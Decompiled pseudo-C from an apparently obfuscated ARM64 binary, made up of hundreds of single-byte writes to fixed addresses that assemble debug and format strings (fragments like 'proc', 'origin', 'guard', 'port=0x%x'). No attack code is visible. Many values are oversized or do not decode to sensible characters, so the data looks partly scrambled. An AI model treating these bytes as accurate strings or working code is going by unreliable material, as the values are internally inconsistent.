    *(uint8_t *)(0x101fa0f50 + 0x12) = 0x96;  /* 0x1013cea34 */
    *(uint8_t *)(0x101fa0f50 + 0x13) = (0x65 & ~ 0x4) | 0x0;  /* 0x1013cea54 */
    *(uint8_t *)(0x101fa0f50 + 0x14) = 0x93 | (0x6c & ~ 0xff);  /* 0x1013cea74 */
    *(uint8_t *)(0x101fa0f50 + 0x15) = (0xd7 & ~ 0x44) | 0x0 ^ 0xcccccccc;  /* 0x1013cea8c */
    *(uint8_t *)(0x101fa0f50 + 0x16) = (0x2b | ~ 0xa7) & 0xf7;  /* 0x1013ceab0 */
    *(uint8_t *)(0x101fa0f50 + 0x17) = 0x74;  /* 0x1013ceac8 */
    *(uint8_t *)(0x101fa0f50 + 0x18) = (0x58 & ~ 0xe1) | 0xa1 ^ 0xd8;  /* 0x1013ceadc */
    *(uint8_t *)(0x101fa0f50 + 0x19) = 0xcf & (0x3b | ~ 0x4f);  /* 0x1013ceb04 */
    *(uint8_t *)(0x101fa0f50 + 0x1a) = 0x65;  /* 0x1013ceb14 */
    *(uint8_t *)(0x101fa0f50 + 0x1b) = 0x1f;  /* 0x1013ceb24 */
    *(uint8_t *)(0x101fa0f50 + 0x1c) = 0x25;  /* 0x1013ceb30 */
    *(uint8_t *)(0x101fa0f50 + 0x1d) = 0x93 | (0x4c & ~ 0xd7);  /* 0x1013ceb54 */
    *(uint8_t *)(0x101fa0f50 + 0x1e) = 0xa;  /* 0x1013ceb70 */
    *(uint8_t *)(0x101fa0f50 + 0x1f) = (0x4f & ~ 0xdf) | 0x90 ^ 0x90;  /* 0x1013ceb88 */
    *(uint8_t *)(0x101fa10c0) = 0x70;  /* 0x1013ceba8 */
    *(uint8_t *)(0x101fa10c0 + 0x1) = 0x72;  /* 0x1013cebb8 */
    *(uint8_t *)(0x101fa10c0 + 0x2) = 0x6f;  /* 0x1013cebc8 */
    *(uint8_t *)(0x101fa10c0 + 0x3) = 0xdd;  /* 0x1013cebe4 */
    *(uint8_t *)(0x101fa10c0 + 0x4) = (0x7c & ~ 0x2) | 0x2 ^ 0x1b;  /* 0x1013cec04 */
    *(uint8_t *)(0x101fa10c0 + 0x5) = 0x7a;  /* 0x1013cec24 */
    *(uint8_t *)(0x101fa10c0 + 0x6) = 0x2a;  /* 0x1013cec3c */
    *(uint8_t *)(0x101fa10c0 + 0x7) = (0x70 & ~ 0xdf) | 0x8f ^ 0xdddddddd;  /* 0x1013cec4c */
    *(uint8_t *)(0x101fa10c0 + 0x8) = 0x65;  /* 0x1013cec58 */
    *(uint8_t *)(0x101fa10c0 + 0x9) = (0x17 & ~ 0x64) | 0x60;  /* 0x1013cec6c */
    *(uint8_t *)(0x101fa10c0 + 0xa) = 0x7f;  /* 0x1013cec80 */
    *(uint8_t *)(0x101fa10c0 + 0xb) = 0x6f;  /* 0x1013cec90 */
    *(uint8_t *)(0x101fa10c0 + 0xc) = 0x77;  /* 0x1013ceca8 */
    *(uint8_t *)(0x101fa10c0 + 0xd) = 0x65;  /* 0x1013cecbc */
    *(uint8_t *)(0x101fa10c0 + 0xe) = 0x5f;  /* 0x1013ceccc */
    *(uint8_t *)(0x101fa10c0 + 0xf) = 0x6f;  /* 0x1013cecd8 */
    *(uint8_t *)(0x101fa10c0 + 0x10) = 0x72;  /* 0x1013cece8 */
    *(uint8_t *)(0x101fa10c0 + 0x11) = 0x6f;  /* 0x1013ced00 */
    *(uint8_t *)(0x101fa10c0 + 0x12) = 0x67;  /* 0x1013ced0c */
    *(uint8_t *)(0x101fa10c0 + 0x13) = 0x69;  /* 0x1013ced1c */
    *(uint8_t *)(0x101fa10c0 + 0x14) = 0x6e;  /* 0x1013ced34 */
    *(uint8_t *)(0x101fa10c0 + 0x15) = (0x9a | ~ 0x4) & 0x65;  /* 0x1013ced40 */
    *(uint8_t *)(0x101fa10c0 + 0x16) = 0x6c;  /* 0x1013ced4c */
    *(uint8_t *)(0x101fa10c0 + 0x17) = 0xc6;  /* 0x1013ced68 */
    *(uint8_t *)(0x101fa10c0 + 0x18) = 0x7b;  /* 0x1013ced7c */
    *(uint8_t *)(0x101fa10c0 + 0x19) = 0x55555574;  /* 0x1013ced8c */
    *(uint8_t *)(0x101fa10c0 + 0x1a) = 0x61;  /* 0x1013ced9c */
    *(uint8_t *)(0x101fa10c0 + 0x1b) = 0x74;  /* 0x1013cedac */
    *(uint8_t *)(0x101fa10c0 + 0x1c) = 0x75;  /* 0x1013cedc0 */
    *(uint8_t *)(0x101fa10c0 + 0x1d) = 0xc2;  /* 0x1013cedcc */
    *(uint8_t *)(0x101fa10c0 + 0x1e) = 0x35;  /* 0x1013cede4 */
    *(uint8_t *)(0x101fa10c0 + 0x1f) = 0x7e;  /* 0x1013cedfc */
    *(uint8_t *)(0x101fa10c0 + 0x20) = 0xa;  /* 0x1013cee08 */
    *(uint8_t *)(0x101fa10c0 + 0x21) = 0x0;  /* 0x1013cee18 */
    *(uint8_t *)(0x101fa1230) = 0x25;  /* 0x1013cee40 */
    *(uint8_t *)(0x101fa1230 + 0x1) = 0xffffff73;  /* 0x1013cee4c */
    *(uint8_t *)(0x101fa1230 + 0x2) = (0x74 & ~ 0xc9) | 0x89 ^ 0xffffff87;  /* 0x1013cee60 */
    *(uint8_t *)(0x101fa1230 + 0x3) = 0x3d;  /* 0x1013cee84 */
    *(uint8_t *)(0x101fa1230 + 0x4) = 0x70;  /* 0x1013cee94 */
    *(uint8_t *)(0x101fa1230 + 0x5) = (0x42 & ~ 0x21) | 0x21;  /* 0x1013ceea8 */
    *(uint8_t *)(0x101fa1230 + 0x6) = 0xc7 & (0x3a | ~ 0x7);  /* 0x1013ceebc */
    *(uint8_t *)(0x101fa1230 + 0x7) = 0x3f;  /* 0x1013ceed0 */
    *(uint8_t *)(0x101fa1230 + 0x8) = 0x78;  /* 0x1013ceee0 */
    *(uint8_t *)(0x101fa1230 + 0x9) = 0x35;  /* 0x1013ceef4 */
    *(uint8_t *)(0x101fa1230 + 0xa) = 0x6c;  /* 0x1013cef00 */
    *(uint8_t *)(0x101fa1230 + 0xb) = 0x6c;  /* 0x1013cef10 */
    *(uint8_t *)(0x101fa1230 + 0xc) = 0x80;  /* 0x1013cef28 */
    *(uint8_t *)(0x101fa1230 + 0xd) = 0x3e;  /* 0x1013cef3c */
    *(uint8_t *)(0x101fa1230 + 0xe) = 0x72;  /* 0x1013cef48 */
    *(uint8_t *)(0x101fa1230 + 0xf) = 0x61;  /* 0x1013cef54 */
    *(uint8_t *)(0x101fa1230 + 0x10) = 0x77;  /* 0x1013cef60 */
    *(uint8_t *)(0x101fa1230 + 0x11) = 0x7f;  /* 0x1013cef78 */
    *(uint8_t *)(0x101fa1230 + 0x12) = 0x11111170;  /* 0x1013cef84 */
    *(uint8_t *)(0x101fa1230 + 0x13) = 0x63;  /* 0x1013cef94 */
    *(uint8_t *)(0x101fa1230 + 0x14) = (0x98 & ~ 0xa5) | 0x25;  /* 0x1013cefb0 */
    *(uint8_t *)(0x101fa1230 + 0x15) = 0xdf;  /* 0x1013cefc8 */
    *(uint8_t *)(0x101fa1230 + 0x16) = 0x7b;  /* 0x1013cefdc */
    *(uint8_t *)(0x101fa1230 + 0x17) = 0x25;  /* 0x1013cefec */
    *(uint8_t *)(0x101fa1230 + 0x18) = 0x92 | (0x4d & ~ 0xde);  /* 0x1013cf014 */
    *(uint8_t *)(0x101fa1230 + 0x19) = 0x6c;  /* 0x1013cf024 */
    *(uint8_t *)(0x101fa1230 + 0x1a) = 0xbf & (0x46 | ~ 0x3e);  /* 0x1013cf034 */
    *(uint8_t *)(0x101fa1230 + 0x1b) = 0x20;  /* 0x1013cf040 */
    *(uint8_t *)(0x101fa1230 + 0x1c) = (0x8 & ~ 0x64) | 0x64;  /* 0x1013cf058 */
    *(uint8_t *)(0x101fa1230 + 0x1d) = 0x7a;  /* 0x1013cf070 */
    *(uint8_t *)(0x101fa1230 + 0x1e) = 0x3f;  /* 0x1013cf084 */
    *(uint8_t *)(0x101fa1230 + 0x1f) = 0x30;  /* 0x1013cf094 */
    *(uint8_t *)(0x101fa1230 + 0x20) = 0x78;  /* 0x1013cf0a4 */
    /* 0x1013cf0b0: bfxil w13, w9, #0, #1 */
    *(uint8_t *)(0x101fa1230 + 0x21) = (0xfe & ~ 0xf) ^ 0xd4;  /* 0x1013cf0bc */
    *(uint8_t *)(0x101fa1230 + 0x22) = 0xf3;  /* 0x1013cf0d4 */
    *(uint8_t *)(0x101fa1230 + 0x23) = (0xa7 & ~ 0xfc) | 0x58 ^ 0x37;  /* 0x1013cf0f8 */
    *(uint8_t *)(0x101fa1230 + 0x24) = 0x78;  /* 0x1013cf108 */
    /* 0x1013cf110: bfxil w9, w14, #0, #4 */
    *(uint8_t *)(0x101fa1230 + 0x25) = 0xd0;  /* 0x1013cf118 */
    *(uint8_t *)(0x101fa1230 + 0x26) = 0x72;  /* 0x1013cf124 */
    *(uint8_t *)(0x101fa1230 + 0x27) = 0x63;  /* 0x1013cf13c */
    *(uint8_t *)(0x101fa1230 + 0x28) = (0xdb & ~ 0xac) | 0x24;  /* 0x1013cf158 */
    *(uint8_t *)(0x101fa1230 + 0x29) = 0x5f;  /* 0x1013cf168 */
    *(uint8_t *)(0x101fa1230 + 0x2a) = 0x6c;  /* 0x1013cf174 */
    *(uint8_t *)(0x101fa1230 + 0x2b) = 0x55555572;  /* 0x1013cf180 */
    *(uint8_t *)(0x101fa1230 + 0x2c) = 0x3d;  /* 0x1013cf198 */
    *(uint8_t *)(0x101fa1230 + 0x2d) = 0x34;  /* 0x1013cf1ac */
    *(uint8_t *)(0x101fa1230 + 0x2e) = 0x78;  /* 0x1013cf1b8 */
    *(uint8_t *)(0x101fa1230 + 0x2f) = 0x25;  /* 0x1013cf1c4 */
    *(uint8_t *)(0x101fa1230 + 0x30) = (0x49 & ~ 0x25) | 0x24;  /* 0x1013cf1e8 */
    *(uint8_t *)(0x101fa1230 + 0x31) = 0xffffff6c;  /* 0x1013cf1f4 */
    *(uint8_t *)(0x101fa1230 + 0x32) = 0xf;  /* 0x1013cf208 */
    *(uint8_t *)(0x101fa1230 + 0x33) = 0x20;  /* 0x1013cf214 */
    *(uint8_t *)(0x101fa1230 + 0x34) = 0x73;  /* 0x1013cf22c */
    *(uint8_t *)(0x101fa1230 + 0x35) = 0x8f | (0x60 & ~ 0xef);  /* 0x1013cf240 */
    *(uint8_t *)(0x101fa1230 + 0x36) = 0x7d;  /* 0x1013cf254 */
    *(uint8_t *)(0x101fa1230 + 0x37) = 0xffffff30;  /* 0x1013cf260 */
    *(uint8_t *)(0x101fa1230 + 0x38) = 0x78;  /* 0x1013cf270 */
    *(uint8_t *)(0x101fa1230 + 0x39) = 0x25;  /* 0x1013cf280 */
    *(uint8_t *)(0x101fa1230 + 0x3a) = (0x5 & ~ 0x69) | 0x68;  /* 0x1013cf298 */
    *(uint8_t *)(0x101fa1230 + 0x3b) = 0x6d;  /* 0x1013cf2ac */
    *(uint8_t *)(0x101fa1230 + 0x3c) = 0x78;  /* 0x1013cf2bc */
    *(uint8_t *)(0x101fa1230 + 0x3d) = 0xe1;  /* 0x1013cf2d4 */
    *(uint8_t *)(0x101fa1230 + 0x3e) = (0x53 & ~ 0x35) | 0x24;  /* 0x1013cf2f0 */
    *(uint8_t *)(0x101fa1230 + 0x3f) = 0x7f;  /* 0x1013cf30c */
    *(uint8_t *)(0x101fa1230 + 0x40) = 0x3d;  /* 0x1013cf318 */
    *(uint8_t *)(0x101fa1230 + 0x41) = (0xc5 & ~ 0xbb) | 0x3a ^ 0x4e;  /* 0x1013cf328 */
    *(uint8_t *)(0x101fa1230 + 0x42) = 0xffffff78;  /* 0x1013cf334 */
    *(uint8_t *)(0x101fa1230 + 0x43) = 0x25;  /* 0x1013cf348 */
    *(uint8_t *)(0x101fa1230 + 0x44) = 0x6c;  /* 0x1013cf358 */
    *(uint8_t *)(0x101fa1230 + 0x45) = (0x95 & ~ 0xf9) | 0x68;  /* 0x1013cf374 */
    *(uint8_t *)(0x101fa1230 + 0x46) = 0x78;  /* 0x1013cf380 */
    *(uint8_t *)(0x101fa1230 + 0x47) = 0x20;  /* 0x1013cf38c */
    *(uint8_t *)(0x101fa1230 + 0x48) = 0x77;  /* 0x1013cf3b0 */
    *(uint8_t *)(0x101fa1230 + 0x49) = (0x45 & ~ 0x6f) | 0x2a ^ 0x5a;  /* 0x1013cf3d4 */
    *(uint8_t *)(0x101fa1230 + 0x4a) = (0x2b & ~ 0x58) | 0x50;  /* 0x1013cf3e0 */
    *(uint8_t *)(0x101fa1230 + 0x4b) = 0x72;  /* 0x1013cf3f0 */
    *(uint8_t *)(0x101fa1230 + 0x4c) = 0x3d;  /* 0x1013cf404 */
    *(uint8_t *)(0x101fa1230 + 0x4d) = 0xb3;  /* 0x1013cf420 */
    *(uint8_t *)(0x101fa1230 + 0x4e) = 0x78;  /* 0x1013cf430 */
    *(uint8_t *)(0x101fa1230 + 0x4f) = 0x25;  /* 0x1013cf440 */
    *(uint8_t *)(0x101fa1230 + 0x50) = 0xffffffffffffffff;  /* 0x1013cf454 */
    *(uint8_t *)(0x101fa1230 + 0x51) = 0x20;  /* 0x1013cf460 */
    *(uint8_t *)(0x101fa1230 + 0x52) = 0x76;  /* 0x1013cf474 */
    *(uint8_t *)(0x101fa1230 + 0x53) = 0xffffffffffffffff;  /* 0x1013cf488 */
    *(uint8_t *)(0x101fa1230 + 0x54) = 0x61;  /* 0x1013cf498 */
    *(uint8_t *)(0x101fa1230 + 0x55) = 0x67;  /* 0x1013cf4a8 */
    *(uint8_t *)(0x101fa1230 + 0x56) = 0x77;  /* 0x1013cf4bc */
    *(uint8_t *)(0x101fa1230 + 0x57) = 0x3d;  /* 0x1013cf4cc */
    *(uint8_t *)(0x101fa1230 + 0x58) = 0x30;  /* 0x1013cf4dc */
    *(uint8_t *)(0x101fa1230 + 0x59) = 0xcf & (0x31 | ~ 0x49);  /* 0x1013cf4f8 */
    *(uint8_t *)(0x101fa1230 + 0x5a) = 0xffffffffffffffe7;  /* 0x1013cf50c */
    *(uint8_t *)(0x101fa1230 + 0x5b) = 0x78;  /* 0x1013cf52c */
    *(uint8_t *)(0x101fa1230 + 0x5c) = 0x7d;  /* 0x1013cf548 */
    *(uint8_t *)(0x101fa1230 + 0x5d) = (0x84 & ~ 0x84) | 0x0;  /* 0x1013cf558 */
    *(uint8_t *)(0x101fa0d23) = 0x70;  /* 0x1013cf570 */
    *(uint8_t *)(0x101fa0d23 + 0x1) = 0x63;  /* 0x1013cf580 */
    *(uint8_t *)(0x101fa0d23 + 0x2) = 0x53;  /* 0x1013cf598 */
    *(uint8_t *)(0x101fa1050) = 0x70;  /* 0x1013cf5b8 */
    *(uint8_t *)(0x101fa1050 + 0x1) = 0x72;  /* 0x1013cf5c8 */
    *(uint8_t *)(0x101fa1050 + 0x2) = 0x7f;  /* 0x1013cf5dc */
    *(uint8_t *)(0x101fa1050 + 0x3) = (0xb8 & ~ 0xda) | 0x42;  /* 0x1013cf5f8 */
    *(uint8_t *)(0x101fa1050 + 0x4) = 0xffffff65;  /* 0x1013cf604 */
    *(uint8_t *)(0x101fa1050 + 0x5) = 0x3a;  /* 0x1013cf614 */
    *(uint8_t *)(0x101fa1050 + 0x6) = 0xdc;  /* 0x1013cf62c */
    *(uint8_t *)(0x101fa1050 + 0x7) = (0x45 & ~ 0x95) | 0x90 ^ 0xa3;  /* 0x1013cf64c */
    *(uint8_t *)(0x101fa1050 + 0x8) = (0x53 & ~ 0xcb) | 0x88 ^ 0xfffffff1;  /* 0x1013cf668 */
    *(uint8_t *)(0x101fa1050 + 0x9) = 0x0 | (0x9a & ~ 0x2);  /* 0x1013cf688 */
    *(uint8_t *)(0x101fa1050 + 0xa) = 0x6e;  /* 0x1013cf698 */
    *(uint8_t *)(0x101fa1050 + 0xb) = 0x65;  /* 0x1013cf6a8 */
    *(uint8_t *)(0x101fa1050 + 0xc) = 0x64;  /* 0x1013cf6b4 */
    *(uint8_t *)(0x101fa1050 + 0xd) = 0x2 | (0xe5 & ~ 0x27);  /* 0x1013cf6dc */
    *(uint8_t *)(0x101fa1050 + 0xe) = 0xcf & (0xbe | ~ 0x8e);  /* 0x1013cf6fc */
    *(uint8_t *)(0x101fa1050 + 0xf) = (0xb9 & ~ 0xc1) | 0x40;  /* 0x1013cf714 */
    *(uint8_t *)(0x101fa1050 + 0x10) = 0x25;  /* 0x1013cf724 */
    *(uint8_t *)(0x101fa1050 + 0x11) = (0x75 & ~ 0x19) | 0x8;  /* 0x1013cf740 */
    *(uint8_t *)(0x101fa1050 + 0x12) = 0x92 | (0x21 & ~ 0xb2);  /* 0x1013cf760 */
    *(uint8_t *)(0x101fa1050 + 0x13) = (0xc5 & ~ 0x4a) | 0xa ^ 0xfffffff7;  /* 0x1013cf780 */
    *(uint8_t *)(0x101fa1050 + 0x14) = 0x9b;  /* 0x1013cf7a0 */
    *(uint8_t *)(0x101fa1050 + 0x15) = 0x11111163;  /* 0x1013cf7ac */
    *(uint8_t *)(0x101fa1050 + 0x16) = 0x6e;  /* 0x1013cf7c0 */
    *(uint8_t *)(0x101fa1050 + 0x17) = 0x7f;  /* 0x1013cf7d4 */
    *(uint8_t *)(0x101fa1050 + 0x18) = 0x6e;  /* 0x1013cf7e0 */
    *(uint8_t *)(0x101fa1050 + 0x19) = 0x77777767;  /* 0x1013cf7ec */
    *(uint8_t *)(0x101fa1050 + 0x1a) = (0xe5 & ~ 0x80) | 0x0;  /* 0x1013cf800 */
    *(uint8_t *)(0x101fa1050 + 0x1b) = 0x75;  /* 0x1013cf818 */
    *(uint8_t *)(0x101fa1050 + 0x1c) = (0x2f & ~ 0x12) | 0x10;  /* 0x1013cf830 */
    *(uint8_t *)(0x101fa1050 + 0x1d) = 0x25;  /* 0x1013cf840 */
    /* 0x1013cf84c: bfxil w12, w10, #0, #1 */
    *(uint8_t *)(0x101fa1050 + 0x1e) = 0xfe & ~ 0x65;  /* 0x1013cf854 */
    *(uint8_t *)(0x101fa1050 + 0x1f) = 0x20;  /* 0x1013cf860 */
    *(uint8_t *)(0x101fa1050 + 0x20) = 0x73;  /* 0x1013cf870 */
    *(uint8_t *)(0x101fa1050 + 0x21) = (0x45 & ~ 0xf3) | 0xb2 ^ 0xc2;  /* 0x1013cf89c */
    *(uint8_t *)(0x101fa1050 + 0x22) = 0xffffff72;  /* 0x1013cf8a8 */
    *(uint8_t *)(0x101fa1050 + 0x23) = (0xb2 & ~ 0xdb) | 0x49;  /* 0x1013cf8b4 */
    *(uint8_t *)(0x101fa1050 + 0x24) = 0x7b;  /* 0x1013cf8c8 */
    *(uint8_t *)(0x101fa1050 + 0x25) = 0x70;  /* 0x1013cf8d8 */
    *(uint8_t *)(0x101fa1050 + 0x26) = 0x75;  /* 0x1013cf8f0 */
    *(uint8_t *)(0x101fa1050 + 0x27) = 0x64;  /* 0x1013cf8fc */
    *(uint8_t *)(0x101fa1050 + 0x28) = 0xc7 & (0x3a | ~ 0x7);  /* 0x1013cf914 */
    *(uint8_t *)(0x101fa1050 + 0x29) = (0x85 & ~ 0xb5) | 0x30;  /* 0x1013cf92c */
    *(uint8_t *)(0x101fa1050 + 0x2a) = 0xb9;  /* 0x1013cf94c */
    *(uint8_t *)(0x101fa1050 + 0x2b) = 0xde & (0x21 | ~ 0x4);  /* 0x1013cf968 */
    *(uint8_t *)(0x101fa1050 + 0x2c) = (0xd & ~ 0x1b) | 0x12 ^ 0x7a;  /* 0x1013cf98c */
    *(uint8_t *)(0x101fa1050 + 0x2d) = 0x6c;  /* 0x1013cf99c */
    *(uint8_t *)(0x101fa1050 + 0x2e) = 0x78;  /* 0x1013cf9a8 */
    *(uint8_t *)(0x101fa1050 + 0x2f) = (0x5f & ~ 0x55) | 0x0;  /* 0x1013cf9c4 */
    *(uint8_t *)(0x101fa1050 + 0x30) = (0xe & ~ 0xe) | 0x0;  /* 0x1013cf9dc */
    *(uint8_t *)(0x101fa0ff0) = 0x70;  /* 0x1013cf9fc */
    *(uint8_t *)(0x101fa0ff0 + 0x1) = 0xffffff72;  /* 0x1013cfa08 */
    *(uint8_t *)(0x101fa0ff0 + 0x2) = 0x6f;  /* 0x1013cfa14 */
    *(uint8_t *)(0x101fa0ff0 + 0x3) = (0x64 & ~ 0x6) | 0x2;  /* 0x1013cfa30 */
    *(uint8_t *)(0x101fa0ff0 + 0x4) = 0x65;  /* 0x1013cfa3c */
    *(uint8_t *)(0x101fa0ff0 + 0x5) = 0x3a;  /* 0x1013cfa4c */
    *(uint8_t *)(0x101fa0ff0 + 0x6) = (0x3e & ~ 0x1e) | 0x0;  /* 0x1013cfa64 */
    *(uint8_t *)(0x101fa0ff0 + 0x7) = (0x8d & ~ 0xb9) | 0x30 ^ 0x53;  /* 0x1013cfa84 */
    *(uint8_t *)(0x101fa0ff0 + 0x8) = 0x7f;  /* 0x1013cfa98 */
    *(uint8_t *)(0x101fa0ff0 + 0x9) = 0xcccccc74;  /* 0x1013cfaa4 */
    *(uint8_t *)(0x101fa0ff0 + 0xa) = 0x7f;  /* 0x1013cfabc */
    *(uint8_t *)(0x101fa0ff0 + 0xb) = (0x18 & ~ 0x6b) | 0x63;  /* 0x1013cfad4 */
    *(uint8_t *)(0x101fa0ff0 + 0xc) = 0x92 | (0x2c & ~ 0xb6);  /* 0x1013cfaf0 */
    *(uint8_t *)(0x101fa0ff0 + 0xd) = 0x63;  /* 0x1013cfafc */
    *(uint8_t *)(0x101fa0ff0 + 0xe) = 0x6f;  /* 0x1013cfb14 */
    *(uint8_t *)(0x101fa0ff0 + 0xf) = (0x5c & ~ 0x32) | 0x22;  /* 0x1013cfb2c */
    *(uint8_t *)(0x101fa0ff0 + 0x10) = 0x64;  /* 0x1013cfb3c */
    *(uint8_t *)(0x101fa0ff0 + 0x11) = 0x5f;  /* 0x1013cfb48 */
    *(uint8_t *)(0x101fa0ff0 + 0x12) = 0x6f;  /* 0x1013cfb5c */
    *(uint8_t *)(0x101fa0ff0 + 0x13) = 0x7b;  /* 0x1013cfb70 */
    *(uint8_t *)(0x101fa0ff0 + 0x14) = 0x63;  /* 0x1013cfb7c */
    *(uint8_t *)(0x101fa0ff0 + 0x15) = (0xb9 & ~ 0xdc) | 0x44;  /* 0x1013cfb98 */
    *(uint8_t *)(0x101fa0ff0 + 0x16) = 0x70;  /* 0x1013cfba8 */
    *(uint8_t *)(0x101fa0ff0 + 0x17) = 0x74;  /* 0x1013cfbb4 */
    *(uint8_t *)(0x101fa0ff0 + 0x18) = 0x69;  /* 0x1013cfbc0 */
    *(uint8_t *)(0x101fa0ff0 + 0x19) = 0xf0;  /* 0x1013cfbdc */
    *(uint8_t *)(0x101fa0ff0 + 0x1a) = 0x6e;  /* 0x1013cfbec */
    *(uint8_t *)(0x101fa0ff0 + 0x1b) = 0x5555553d;  /* 0x1013cfbf8 */
    *(uint8_t *)(0x101fa0ff0 + 0x1c) = 0x25;  /* 0x1013cfc04 */
    *(uint8_t *)(0x101fa0ff0 + 0x1d) = 0x77;  /* 0x1013cfc1c */
    *(uint8_t *)(0x101fa0ff0 + 0x1e) = 0xa;  /* 0x1013cfc2c */
    *(uint8_t *)(0x101fa0ff0 + 0x1f) = 0x44;  /* 0x1013cfc54 */
    *(uint8_t *)(0x101fa1110 + 0xc) = 0x77;  /* 0x1013cfc6c */
    *(uint8_t *)(0x101fa1110 + 0xd) = (0xce & ~ 0x73) | 0x31 ^ 0xce;  /* 0x1013cfc7c */
    *(uint8_t *)(0x101fa1110 + 0xe) = 0x2d;  /* 0x1013cfc8c */
    *(uint8_t *)(0x101fa1110 + 0xf) = 0x72;  /* 0x1013cfc9c */
    *(uint8_t *)(0x101fa1110 + 0x10) = 0x73;  /* 0x1013cfcb4 */
    *(uint8_t *)(0x101fa1110 + 0x11) = 0x77;  /* 0x1013cfccc */
    *(uint8_t *)(0x101fa1110 + 0x12) = 0x2d;  /* 0x1013cfcdc */
    *(uint8_t *)(0x101fa1110 + 0x13) = 0xfffffffffffffffb;  /* 0x1013cfcf0 */
    *(uint8_t *)(0x101fa1110 + 0x14) = 0x63;  /* 0x1013cfcfc */
    *(uint8_t *)(0x101fa1110 + 0x15) = 0x2d;  /* 0x1013cfd08 */
    *(uint8_t *)(0x101fa16e0) = 0x25;  /* 0x1013cfd28 */
    *(uint8_t *)(0x101fa16e0 + 0x1) = 0x73;  /* 0x1013cfd38 */
    *(uint8_t *)(0x101fa16e0 + 0x2) = 0x3a;  /* 0x1013cfd48 */
    *(uint8_t *)(0x101fa16e0 + 0x3) = 0x20;  /* 0x1013cfd54 */
    *(uint8_t *)(0x101fa16e0 + 0x4) = 0x67;  /* 0x1013cfd60 */
    *(uint8_t *)(0x101fa16e0 + 0x5) = 0x75;  /* 0x1013cfd70 */
    *(uint8_t *)(0x101fa16e0 + 0x6) = 0x6f;  /* 0x1013cfd84 */
    *(uint8_t *)(0x101fa16e0 + 0x7) = 0x72;  /* 0x1013cfd90 */
    *(uint8_t *)(0x101fa16e0 + 0x8) = (0x8c & ~ 0x1d) | 0x11 ^ 0xf5;  /* 0x1013cfdb4 */
    *(uint8_t *)(0x101fa16e0 + 0x9) = 0x0 | (0xb9 & ~ 0x19);  /* 0x1013cfdd0 */
    *(uint8_t *)(0x101fa16e0 + 0xa) = 0x61;  /* 0x1013cfde4 */
    *(uint8_t *)(0x101fa16e0 + 0xb) = 0x63;  /* 0x1013cfdf0 */
    *(uint8_t *)(0x101fa16e0 + 0xc) = (0xca & ~ 0xbe) | 0x34;  /* 0x1013cfe08 */
    *(uint8_t *)(0x101fa16e0 + 0xd) = 0xa5;  /* 0x1013cfe18 */
    *(uint8_t *)(0x101fa16e0 + 0xe) = 0x6f;  /* 0x1013cfe28 */
    *(uint8_t *)(0x101fa16e0 + 0xf) = 0x6e;  /* 0x1013cfe38 */
    *(uint8_t *)(0x101fa16e0 + 0x10) = 0xffffff20;  /* 0x1013cfe44 */
    *(uint8_t *)(0x101fa16e0 + 0x11) = 0x70;  /* 0x1013cfe50 */
    *(uint8_t *)(0x101fa16e0 + 0x12) = 0x6f;  /* 0x1013cfe60 */
    *(uint8_t *)(0x101fa16e0 + 0x13) = 0xbf & (0x41 | ~ 0x33);  /* 0x1013cfe78 */
    *(uint8_t *)(0x101fa16e0 + 0x14) = 0x75;  /* 0x1013cfe8c */
    *(uint8_t *)(0x101fa16e0 + 0x15) = (0x9b & ~ 0xa6) | 0x24;  /* 0x1013cfea0 */
    *(uint8_t *)(0x101fa16e0 + 0x16) = 0x30;  /* 0x1013cfeac */
    *(uint8_t *)(0x101fa16e0 + 0x17) = 0x78;  /* 0x1013cfebc */
    *(uint8_t *)(0x101fa16e0 + 0x18) = 0x25;  /* 0x1013cfecc */
    /* 0x1013cfedc: bfxil w10, w12, #0, #2 */
    *(uint8_t *)(0x101fa16e0 + 0x19) = 0x90;  /* 0x1013cfee4 */
    *(uint8_t *)(0x101fa16e0 + 0x1a) = 0x7c;  /* 0x1013cfefc */
    *(uint8_t *)(0x101fa16e0 + 0x1b) = (0x23 & ~ 0x5b) | 0x58;  /* 0x1013cff18 */
    *(uint8_t *)(0x101fa16e0 + 0x1c) = 0x20;  /* 0x1013cff24 */
    *(uint8_t *)(0x101fa16e0 + 0x1d) = 0x63;  /* 0x1013cff38 */
    *(uint8_t *)(0x101fa16e0 + 0x1e) = 0xffffff65;  /* 0x1013cff44 */
    *(uint8_t *)(0x101fa16e0 + 0x1f) = 0x68;  /* 0x1013cff50 */
    *(uint8_t *)(0x101fa16e0 + 0x20) = 0x88 | (0x56 & ~ 0xc8);  /* 0x1013cff70 */
    *(uint8_t *)(0x101fa16e0 + 0x21) = (0x61 | ~ 0xe8) & 0xfe;  /* 0x1013cff9c */
    *(uint8_t *)(0x101fa16e0 + 0x22) = 0x69;  /* 0x1013cffa8 */
    *(uint8_t *)(0x101fa16e0 + 0x23) = 0x6f;  /* 0x1013cffb8 */
    *(uint8_t *)(0x101fa16e0 + 0x24) = (0x6e & ~ 0x73) | 0x11 ^ 0x6f;  /* 0x1013cffcc */
    *(uint8_t *)(0x101fa16e0 + 0x25) = 0x3d;  /* 0x1013cffdc */
    *(uint8_t *)(0x101fa16e0 + 0x26) = 0x30;  /* 0x1013cffe8 */
    *(uint8_t *)(0x101fa16e0 + 0x27) = 0x78;  /* 0x1013cfff4 */
    *(uint8_t *)(0x101fa16e0 + 0x28) = 0x25;  /* 0x1013d0000 */
    *(uint8_t *)(0x101fa16e0 + 0x29) = (0x26 & ~ 0x5e) | 0x58;  /* 0x1013d0028 */
    *(uint8_t *)(0x101fa16e0 + 0x2a) = 0xdddddd20;  /* 0x1013d0034 */
    *(uint8_t *)(0x101fa16e0 + 0x2b) = (0x15 | ~ 0x8c) & 0xee;  /* 0x1013d0050 */
    *(uint8_t *)(0x101fa16e0 + 0x2c) = 0xdf & (0x32 | ~ 0x5e);  /* 0x1013d0064 */
    *(uint8_t *)(0x101fa16e0 + 0x2d) = 0xffffffffffffffef;  /* 0x1013d0078 */
    *(uint8_t *)(0x101fa16e0 + 0x2e) = (0x9d & ~ 0xeb) | 0x62;  /* 0x1013d0094 */
    *(uint8_t *)(0x101fa16e0 + 0x2f) = 0x6f;  /* 0x1013d00a0 */
    *(uint8_t *)(0x101fa16e0 + 0x30) = 0x76;  /* 0x1013d00b8 */
    *(uint8_t *)(0x101fa16e0 + 0x31) = 0x3d;  /* 0x1013d00c8 */
    *(uint8_t *)(0x101fa16e0 + 0x32) = 0xffffff30;  /* 0x1013d00e0 */
    *(uint8_t *)(0x101fa16e0 + 0x33) = (0x8c | ~ 0xb) & 0x7b;  /* 0x1013d00f0 */
